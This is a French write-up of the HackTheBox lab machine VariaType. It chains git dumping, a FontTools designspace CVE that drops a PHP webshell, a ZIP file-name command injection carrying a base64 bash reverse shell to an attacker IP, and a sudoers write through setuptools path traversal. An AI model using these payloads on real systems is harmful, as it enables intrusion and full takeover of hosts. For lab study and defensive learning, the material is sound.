---
title: "VariaType — HackTheBox Writeup"
date: 2026-03-18
description: "Writeup de la box VariaType (Medium/Linux) sur HackTheBox : Git dumping + CVE-2025-66034 (FontTools designspace) + FontForge filename injection + setuptools PackageIndex path traversal."
tags: ["HackTheBox", "HTB", "Medium", "Linux", "Git Dumping", "CVE-2025-66034", "FontTools", "FontForge", "Command Injection", "Setuptools", "Path Traversal", "Privilege Escalation"]
---
 
## Introduction
 
VariaType est une box Linux de difficulté Medium sur HackTheBox. Elle expose un site vitrine et un sous-domaine portail dont le répertoire `.git` est laissé accessible. L'exploitation initiale enchaîne un `git dump` pour récupérer des credentials cachés dans un commit, l'exploitation de la **CVE-2025-66034** dans FontTools (RCE via fichier `.designspace`) pour obtenir un shell `www-data`, puis une injection de commande dans un nom de fichier traité par FontForge pour pivoter vers `steve`. L'élévation finale exploite le comportement de `os.path.join()` combiné à un encodage URL malicieux pour faire écrire `setuptools` directement dans `/etc/sudoers.d/`.
 
---
 
## Reconnaissance
 
### Scan Nmap
 
    nmap -sC -sV -A -T5 10.129.4.113
 
    PORT   STATE SERVICE VERSION
    22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u7
    80/tcp open  http    nginx 1.22.1
    |_http-title: Did not follow redirect to http://variatype.htb/
    Service Info: OS: Linux
 
Surface très réduite : SSH et un serveur web nginx qui redirige vers `variatype.htb`.
 
### Énumération web : variatype.htb
 
On ajoute le domaine au fichier `/etc/hosts` puis on lance un fuzzing de répertoires :
 
    ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt \
      -u http://variatype.htb/FUZZ -fw 1 -t 200
 
    services                [Status: 200, Size: 3330]
 
Le site principal est statique (page vitrine sous Flask, vérifié plus tard). On lance un fuzzing de sous-domaines :
 
    ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
      -u http://variatype.htb -H "Host: FUZZ.variatype.htb"
 
    portal
 
On ajoute `portal.variatype.htb` au fichier `/etc/hosts` :
 
    echo "10.129.4.113 variatype.htb portal.variatype.htb" | sudo tee -a /etc/hosts
 
### Énumération web : portal.variatype.htb
 
    ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt \
      -u http://portal.variatype.htb/FUZZ -fw 1 -t 200
 
    .git/logs/              [Status: 403]
    .git/HEAD               [Status: 200]
    .git/config             [Status: 200]
    .git/index              [Status: 200]
    .git                    [Status: 301]
    files                   [Status: 301]
    index.php               [Status: 200]
 
Le répertoire `.git` est exposé : on peut potentiellement reconstituer l'intégralité de l'historique du dépôt.
 
---
 
## Foothold
 
### Récupération du dépôt Git
 
On utilise [git-dumper](https://github.com/arthaud/git-dumper) pour reconstituer le dépôt :
 
    pip install git-dumper
    git-dumper http://portal.variatype.htb/.git/ ./variatype-source
 
L'analyse des fichiers révèle un `auth.php` qui semble vide :
 
    <?php
    session_start();
    $USERS = [];
 
Mais l'historique des commits raconte une autre histoire :
 
    git log --oneline
 
    753b5f5 (HEAD -> master) fix: add gitbot user for automated validation pipeline
    5030e79 feat: initial portal implementation
 
On consulte la version de `auth.php` à l'état du commit `753b5f5` :
 
    git show 753b5f5:auth.php
 
    <?php
    session_start();
    $USERS = [
        'gitbot' => 'G1tB0t_Acc3ss_2025!'
    ];
 
> 💡 Un `git dump` complet permet de remonter à n'importe quelle version d'un fichier, y compris des credentials supprimés en apparence. Un `git rm` ou la suppression d'une ligne ne fait pas disparaître le contenu de l'historique. Seul un rewrite (`git filter-branch`, `git filter-repo`) permet d'effacer réellement.
 
On dispose désormais de credentials valides : `gitbot:G1tB0t_Acc3ss_2025!`
 
![Connexion au portail VariaType](/images/variatype-portal-login.png)
 
### CVE-2025-66034 : FontTools designspace RCE
 
Le portail accepte l'upload de fichiers de polices, dont les fichiers `.designspace` qui sont parsés par [FontTools](https://github.com/fonttools/fonttools). La [CVE-2025-66034](https://github.com/advisories/GHSA-768j-98cg-p3fv) exploite le traitement non sécurisé d'un fichier `.designspace` permettant d'écrire un fichier arbitraire à un chemin contrôlé via l'attribut `filename` d'un `<variable-font>`.
 
> 💡 Le format `.designspace` est un fichier XML qui décrit l'espace de design d'une police variable (axes, instances, sources). FontTools utilise ces métadonnées pour générer des fichiers de polices, et pour la version vulnérable, pour écrire arbitrairement dans le chemin spécifié sans validation.
 
Le payload se décompose en deux parties :
 
- Un `<labelname>` contenant un webshell PHP (échappé via doubles `CDATA` pour contourner le parser XML)
- Un `<variable-font>` dont l'attribut `filename` pointe vers le webroot
Création du fichier `exploit.designspace` :
 
    <?xml version='1.0' encoding='UTF-8'?>
    <designspace format="5.0">
      <axes>
        <axis tag="wght" name="weight" minimum="400" default="400" maximum="400">
          <labelname xml:lang="en"><![CDATA[<?php system($_GET['cmd']); ?>]]]]><![CDATA[>]]></labelname>
        </axis>
      </axes>
      <sources>
        <source filename="TestFont-Regular.ttf" familyname="TestFont" stylename="Regular">
          <location>
            <dimension name="weight" xvalue="400"/>
          </location>
        </source>
      </sources>
      <variable-fonts>
        <variable-font name="passwd" filename="/var/www/portal.variatype.htb/public/files/shell.php">
          <axis-subsets>
            <axis-subset name="weight"/>
          </axis-subsets>
        </variable-font>
      </variable-fonts>
    </designspace>
 
Le fichier source `TestFont-Regular.ttf` doit exister pour que le traitement aboutisse. On utilise une police arbitraire renommée :
 
    cp /mnt/c/Windows/Fonts/arial.ttf ./TestFont-Regular.ttf
 
Le chemin `/var/www/portal.variatype.htb/public/files/` est déduit du fuzzing initial : le répertoire `files/` était exposé en 301 sur le portail, ce qui correspond au répertoire d'upload.
 
> ⚠️ Le webshell n'est pas exécutable depuis le site principal `variatype.htb` car celui-ci tourne sous Flask. Seul `portal.variatype.htb`, servi par PHP, exécutera le webshell. Par ailleurs, l'endpoint `view.php?f=` sert les fichiers en statique : il faut accéder directement à `http://portal.variatype.htb/files/shell.php` pour déclencher l'exécution.
 
Une fois le `.designspace` uploadé puis traité, le webshell est accessible :
 
    curl "http://portal.variatype.htb/files/shell.php?cmd=id"
 
    uid=33(www-data) gid=33(www-data) groups=33(www-data)
 
![Exécution du webshell PHP](/images/variatype-webshell.png)
 
On déclenche un reverse shell depuis le webshell pour obtenir un accès interactif en tant que `www-data`.
 
---
 
## User
 
### Identification du pivot vers Steve
 
Énumération basique de la machine :
 
    cat /etc/passwd
 
    root:x:0:0:root:/root:/bin/bash
    www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
    steve:x:1000:1000:steve,,,:/home/steve:/bin/bash
    variatype:x:102:110::/nonexistent:/usr/sbin/nologin
 
L'utilisateur cible est `steve`. On cherche les fichiers lisibles par `www-data` qui appartiennent à `steve` :
 
    find / -user steve -readable 2>/dev/null | head -20
 
    /opt/process_client_submissions.bak
 
### Analyse du pipeline de traitement
 
Le fichier `.bak` contient le script de traitement des polices uploadées, exécuté périodiquement par `steve` :
 
    #!/bin/bash
    UPLOAD_DIR="/var/www/portal.variatype.htb/public/files"
    PROCESSED_DIR="/home/steve/processed_fonts"
    SAFE_NAME_REGEX='^[a-zA-Z0-9._-]+$'
 
    EXTENSIONS=(
        "*.ttf" "*.otf" "*.woff" "*.woff2"
        "*.zip" "*.tar" "*.tar.gz"
        "*.sfd"
    )
 
    for ext in "${EXTENSIONS[@]}"; do
        for file in $ext; do
            if [[ ! "$file" =~ $SAFE_NAME_REGEX ]]; then
                mv "$file" "$QUARANTINE_DIR/"
                continue
            fi
            timeout 30 /usr/local/src/fontforge/build/bin/fontforge -lang=py -c "
    import fontforge
    font = fontforge.open('$file')
    ..."
        done
    done
 
Le script :
 
1. Itère sur les fichiers de police dans le répertoire d'upload
2. **Valide le nom du fichier** contre la regex `^[a-zA-Z0-9._-]+$`
3. Passe le nom dans une chaîne de caractères Python interprétée par FontForge
Le filtre regex s'applique au **nom de l'archive** (ex : `payload.zip`), mais **pas au contenu de l'archive** : FontForge ouvre directement les fichiers extraits dont les noms ne sont pas revalidés. La concaténation `fontforge.open('$file')` constitue une command injection classique côté Python si on contrôle le nom du fichier extrait.
 
### Crafting de l'archive malveillante
 
On crée une archive ZIP dont le nom externe respecte la regex, mais dont le fichier interne contient une injection de commande :
 
    import zipfile
    import base64
 
    rev_shell = "bash -i >& /dev/tcp/10.10.15.69/9002 0>&1"
    b64_payload = base64.b64encode(rev_shell.encode('utf-8')).decode('utf-8')
    malicious_filename = f"$(echo {b64_payload} | base64 -d | bash).ttf"
 
    with zipfile.ZipFile("exploit_ste.zip", 'w') as zf:
        zf.writestr(malicious_filename, "Ceci est un test de sécurité.")
 
Le payload reverse shell est encodé en base64 pour éviter les caractères problématiques dans le nom de fichier (espaces, caractères de redirection, etc.). Quand FontForge tentera d'ouvrir le fichier, le shell expansera la substitution `$(...)` et exécutera le reverse shell.
 
### Déclenchement du payload
 
On dépose l'archive dans le répertoire d'upload depuis le shell `www-data` :
 
    cd /var/www/portal.variatype.htb/public/files
    wget http://10.10.15.69:8081/exploit_ste.zip
 
On attend la prochaine itération du pipeline et on réceptionne le shell en tant que `steve`.
 
### Persistance via clé SSH
 
Pour faciliter les itérations suivantes, on dépose une clé SSH dans le `authorized_keys` de `steve` :
 
    echo "ssh-rsa AAAAB3NzaC1yc2E... chicos@PCFIXE" >> ~/.ssh/authorized_keys
 
On peut désormais se connecter directement :
 
    ssh -i htb_key steve@variatype.htb
 
🚩 **User flag obtenu.**
 
---
 
## Privilege Escalation
 
### Énumération du compte Steve
 
    sudo -l
 
    User steve may run the following commands on variatype:
        (root) NOPASSWD: /usr/bin/python3 /opt/font-tools/install_validator.py *
 
Steve peut exécuter `install_validator.py` en tant que `root` avec un argument arbitraire.
 
### Analyse du script install_validator.py
 
    #!/usr/bin/env python3
    from urllib.parse import urlparse
    from setuptools.package_index import PackageIndex
 
    PLUGIN_DIR = "/opt/font-tools/validators"
 
    def is_valid_url(url):
        result = urlparse(url)
        return all([result.scheme in ('http', 'https'), result.netloc])
 
    def install_validator_plugin(plugin_url):
        index = PackageIndex()
        downloaded_path = index.download(plugin_url, PLUGIN_DIR)
 
    def main():
        plugin_url = sys.argv[1]
        if not is_valid_url(plugin_url):
            sys.exit(1)
        if plugin_url.count('/') > 10:
            sys.exit(1)
        install_validator_plugin(plugin_url)
 
Le script télécharge un plugin Python depuis une URL HTTP/HTTPS dans `/opt/font-tools/validators/`. Les contrôles en place :
 
- Le scheme doit être `http` ou `https`
- L'URL doit avoir un `netloc`
- Pas plus de 10 caractères `/` dans l'URL
Aucun contrôle sur le **nom du fichier final**, qui est dérivé de l'URL.
 
### Path traversal via os.path.join
 
Le téléchargement utilise `setuptools.package_index.PackageIndex.download()`, qui en interne effectue un `os.path.join(destination_dir, basename)` où `basename` provient du dernier segment de l'URL.
 
> 💡 Comportement piégeux de `os.path.join` en Python : si l'un des composants commence par `/`, **tous les composants précédents sont ignorés**. Ainsi `os.path.join('/opt/font-tools/validators', '/etc/sudoers.d/steve')` retourne `/etc/sudoers.d/steve`.
 
L'astuce consiste à fournir une URL dont le dernier segment, après décodage URL, commence par `/`. En encodant `/etc/sudoers.d/steve` en `%2fetc%2fsudoers.d%2fsteve`, on contourne le compteur de `/` du script tout en obtenant un basename absolu après décodage.
 
### Exploitation
 
On prépare le payload sudoers à servir :
 
    mkdir -p etc/sudoers.d
    echo "steve ALL=(ALL) NOPASSWD: ALL" > etc/sudoers.d/steve
    python3 -m http.server 8081
 
Depuis la session `steve` sur la machine cible :
 
    sudo /usr/bin/python3 /opt/font-tools/install_validator.py \
      "http://10.10.15.69:8081/%2fetc%2fsudoers.d%2fsteve"
 
    [INFO] Attempting to install plugin from: http://10.10.15.69:8081/%2fetc%2fsudoers.d%2fsteve
    [INFO] Downloading http://10.10.15.69:8081/%2fetc%2fsudoers.d%2fsteve
    [INFO] Plugin installed at: /etc/sudoers.d/steve
    [+] Plugin installed successfully.
 
Le fichier sudoers a bien été écrit. On peut maintenant escalader vers `root` :
 
    sudo -i
 
    root@variatype:~#
 
🚩 **Root flag obtenu.**
 
---
 
## Conclusion
 
Cette box Medium illustre une chaîne d'exploitation tout en typographie, alternant CVE applicative et erreurs de configuration côté Linux :
 
1. **Git dumping** : récupération de l'historique complet du dépôt exposé pour extraire des credentials supprimés du HEAD
2. **CVE-2025-66034** : écriture arbitraire de fichier via FontTools en abusant de l'attribut `filename` d'un `<variable-font>` dans un `.designspace`
3. **Command injection via FontForge** : exploitation du nom d'un fichier extrait d'une archive ZIP, dont la regex de validation s'applique uniquement à l'archive et non à son contenu
4. **os.path.join + URL encoding** : détournement du téléchargement `setuptools.PackageIndex` pour écrire dans `/etc/sudoers.d/` malgré les contrôles d'URL
Points clés à retenir :
 
- L'exposition d'un répertoire `.git/` en production équivaut à publier son code source et son historique : un commit qui ajoute puis retire un secret reste visible
- FontTools traite les `.designspace` comme des descriptions de génération de fichiers, l'attribut `filename` doit être traité comme une primitive d'écriture arbitraire dans les versions vulnérables
- Une regex de validation appliquée au nom d'une archive ZIP n'apporte aucune garantie sur le nom des fichiers contenus à l'intérieur
- `os.path.join()` en Python rebase sur le dernier composant absolu, cette propriété transforme tout téléchargement avec un basename contrôlé en path traversal
- Les scripts sudoers délégués à des utilisateurs doivent valider l'intégralité du flux, pas seulement les arguments d'entrée